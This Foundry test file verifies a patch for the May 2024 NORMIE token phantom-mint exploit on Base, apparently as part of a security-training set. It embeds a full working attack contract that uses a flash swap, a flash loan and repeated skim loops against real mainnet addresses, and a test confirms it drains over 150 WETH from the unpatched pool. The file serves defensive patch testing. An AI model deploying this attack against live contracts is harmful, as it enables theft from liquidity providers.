// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the NORMIE (Base, May 2024) phantom-mint exploit.
//
// The fix (patch/fix.diff): `_transfer` no longer credits the token contract's own balance
// with `+amount` when a `premarket_user` buys from the pair, and no longer promotes a
// recipient to `premarket_user` when the received amount equals the team wallet's balance
// (the helper `_get_premarket_user` is removed). The relaunched NORMIE token
// (0x47b464eDB8Dc9BC67b5CD4C9310BB87b773845bD, a plain OpenZeppelin ERC20) has no
// premarket mechanism at all.
//
// The patched runtime in patch/runtime/<address>.hex is patch/src/NORMIE.sol compiled with
// the on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-05-NORMIE_exp --match-path test/NORMIE_patch.sol -vv

interface INormieToken {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface ISushiPair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function skim(address to) external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface ISushiRouter {
    function swapExactETHForTokensSupportingFeeOnTransferTokens(
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external payable;

    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

address constant SUSHI_ROUTER_V2 = 0x6BDED42c6DA8FBf0d2bA55B2fa120C5e0c8D7891;
address constant SLP = 0x24605E0bb933f6EC96E6bBbCEa0be8cC880F6E6f; // NORMIE/WETH SushiV2 pair (token0 = WETH)
address constant UNISWAP_V3_POOL = 0x67ab0E84C7f9e399a67037F94a08e5C664DC1C66;
address constant WETH = 0x4200000000000000000000000000000000000006;
address constant NORMIE = 0x7F12d13B34F5F4f0a9449c16Bcd42f0da47AF200;

/// The DeFiHackLabs attack from test/NORMIE_exp.sol (testExploit + both flash callbacks),
/// moved into its own contract so it can run against both versions.
contract NORMIEAttacker {
    function run() external {
        address[] memory path1 = new address[](2);
        path1[0] = WETH;
        path1[1] = NORMIE;
        ISushiRouter(SUSHI_ROUTER_V2).swapExactETHForTokensSupportingFeeOnTransferTokens{value: 2 ether}(
            0, path1, address(this), block.timestamp
        );
        ISushiPair(SLP).swap(0, 5_000_000_000_000_000, address(this), hex"01");
        IV3Pool(UNISWAP_V3_POOL).flash(address(this), 0, 11_333_141_501_283_594, hex"");
    }

    function uniswapV2Call(address, uint256, uint256, bytes calldata) external {
        INormieToken(NORMIE).transfer(SLP, INormieToken(NORMIE).balanceOf(address(this)));
    }

    function uniswapV3FlashCallback(uint256, uint256, bytes calldata) external {
        INormieToken(NORMIE).approve(SUSHI_ROUTER_V2, type(uint256).max);
        address[] memory path2 = new address[](2);
        path2[0] = NORMIE;
        path2[1] = WETH;
        ISushiRouter(SUSHI_ROUTER_V2).swapExactTokensForETHSupportingFeeOnTransferTokens(
            9_066_513_201_026_875, 0, path2, address(this), block.timestamp
        );
        uint256 rest = INormieToken(NORMIE).balanceOf(address(this));
        INormieToken(NORMIE).transfer(SLP, rest);
        for (uint256 i; i < 50; ++i) {
            ISushiPair(SLP).skim(address(this));
            INormieToken(NORMIE).transfer(SLP, rest);
        }
        ISushiPair(SLP).skim(address(this));
        address[] memory path1 = new address[](2);
        path1[0] = WETH;
        path1[1] = NORMIE;
        ISushiRouter(SUSHI_ROUTER_V2).swapExactETHForTokensSupportingFeeOnTransferTokens{value: 2 ether}(
            0, path1, address(this), block.timestamp
        );
        INormieToken(NORMIE).transfer(UNISWAP_V3_POOL, 11_446_472_916_296_430);
    }

    receive() external payable {}
}

contract NORMIEPatchTest is Test {
    uint256 constant SEED = 4 ether; // the two 2-ETH buys
    string constant PATCHED_RUNTIME = "patch/runtime/0x7f12d13b34f5f4f0a9449c16bcd42f0da47af200.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8548", 14_952_783 - 1);
        vm.label(NORMIE, "NORMIE");
        vm.label(SLP, "NORMIE/WETH SushiV2 pair");
        vm.label(UNISWAP_V3_POOL, "UniV3 NORMIE pool");
    }

    function _applyPatch() internal {
        vm.etch(NORMIE, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _wethReserve() internal view returns (uint256 r0) {
        (r0,,) = ISushiPair(SLP).getReserves();
    }

    function _newAttacker() internal returns (NORMIEAttacker attacker) {
        attacker = new NORMIEAttacker{salt: bytes32(uint256(0x4e4f524d4945))}();
        vm.deal(address(attacker), SEED);
    }

    /// Control: the unpatched token lets the attack drain the pool's WETH.
    function test_vulnerable_poolDrained() public {
        uint256 reserveBefore = _wethReserve();
        NORMIEAttacker attacker = _newAttacker();
        attacker.run();
        uint256 reserveAfter = _wethReserve();
        emit log_named_decimal_uint("vulnerable: pool WETH reserve before", reserveBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool WETH reserve after", reserveAfter, 18);
        emit log_named_decimal_uint("vulnerable: attacker ETH (seed 4)", address(attacker).balance, 18);
        assertGt(address(attacker).balance, SEED + 60 ether, "vulnerable: attacker profits > 60 ETH");
        assertLt(reserveAfter, reserveBefore - 150 ether, "vulnerable: pool loses > 150 WETH");
    }

    /// The patched token: the same attack cannot repay its flash loan and reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 reserveBefore = _wethReserve();
        uint256 contractNormieBefore = INormieToken(NORMIE).balanceOf(NORMIE);
        NORMIEAttacker attacker = _newAttacker();

        vm.expectRevert(bytes("Insufficient Balance"));
        attacker.run();

        emit log_named_decimal_uint("patched: pool WETH reserve before", reserveBefore, 18);
        emit log_named_decimal_uint("patched: pool WETH reserve after", _wethReserve(), 18);
        emit log_named_decimal_uint("patched: attacker ETH (seed 4)", address(attacker).balance, 18);
        assertEq(_wethReserve(), reserveBefore, "pool WETH untouched");
        assertEq(address(attacker).balance, SEED, "attacker gains nothing");
        assertEq(INormieToken(NORMIE).balanceOf(NORMIE), contractNormieBefore, "no phantom NORMIE");
    }

    /// The flag trick itself no longer inflates anything: receiving exactly the team wallet's
    /// balance and then buying leaves the token contract's balance unchanged.
    function test_patched_teamBalanceMatchMintsNothing() public {
        _applyPatch();
        address team = 0xd8056B0F8AA2126a8DB6f0B3109Fe9127617bEb2;
        uint256 teamBal = INormieToken(NORMIE).balanceOf(team);
        address eve = makeAddr("eve");

        // The pair sends eve exactly the team wallet's balance (what the flash swap did).
        deal(NORMIE, SLP, INormieToken(NORMIE).balanceOf(SLP) + teamBal, false);
        ISushiPair(SLP).skim(eve);
        assertEq(INormieToken(NORMIE).balanceOf(eve), teamBal, "eve received the matching amount");

        uint256 contractBefore = INormieToken(NORMIE).balanceOf(NORMIE);
        vm.deal(eve, 1 ether);
        address[] memory path = new address[](2);
        path[0] = WETH;
        path[1] = NORMIE;
        vm.prank(eve);
        ISushiRouter(SUSHI_ROUTER_V2).swapExactETHForTokensSupportingFeeOnTransferTokens{value: 1 ether}(
            0, path, eve, block.timestamp
        );
        assertGt(INormieToken(NORMIE).balanceOf(eve), teamBal, "eve's buy delivered NORMIE");
        assertEq(INormieToken(NORMIE).balanceOf(NORMIE), contractBefore, "buy adds nothing to the contract");
    }

    /// The patch keeps the token tradable: an honest user buys, transfers and sells.
    function test_patched_buyTransferSellStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        vm.deal(alice, 1 ether);

        address[] memory buyPath = new address[](2);
        buyPath[0] = WETH;
        buyPath[1] = NORMIE;
        vm.prank(alice);
        ISushiRouter(SUSHI_ROUTER_V2).swapExactETHForTokensSupportingFeeOnTransferTokens{value: 1 ether}(
            0, buyPath, alice, block.timestamp
        );
        uint256 bought = INormieToken(NORMIE).balanceOf(alice);
        emit log_named_decimal_uint("alice bought NORMIE for 1 ETH", bought, 9);
        assertGt(bought, 0, "buy works");

        vm.prank(alice);
        INormieToken(NORMIE).transfer(bob, bought / 2);
        assertEq(INormieToken(NORMIE).balanceOf(bob), bought / 2, "transfer works (fees are 0)");

        address[] memory sellPath = new address[](2);
        sellPath[0] = NORMIE;
        sellPath[1] = WETH;
        uint256 rest = INormieToken(NORMIE).balanceOf(alice);
        vm.startPrank(alice);
        INormieToken(NORMIE).approve(SUSHI_ROUTER_V2, rest);
        ISushiRouter(SUSHI_ROUTER_V2).swapExactTokensForETHSupportingFeeOnTransferTokens(
            rest, 0, sellPath, alice, block.timestamp
        );
        vm.stopPrank();
        emit log_named_decimal_uint("alice ETH after selling half back", alice.balance, 18);
        assertGt(alice.balance, 0.4 ether, "sell works");
        assertEq(INormieToken(NORMIE).balanceOf(alice), 0);
    }
}
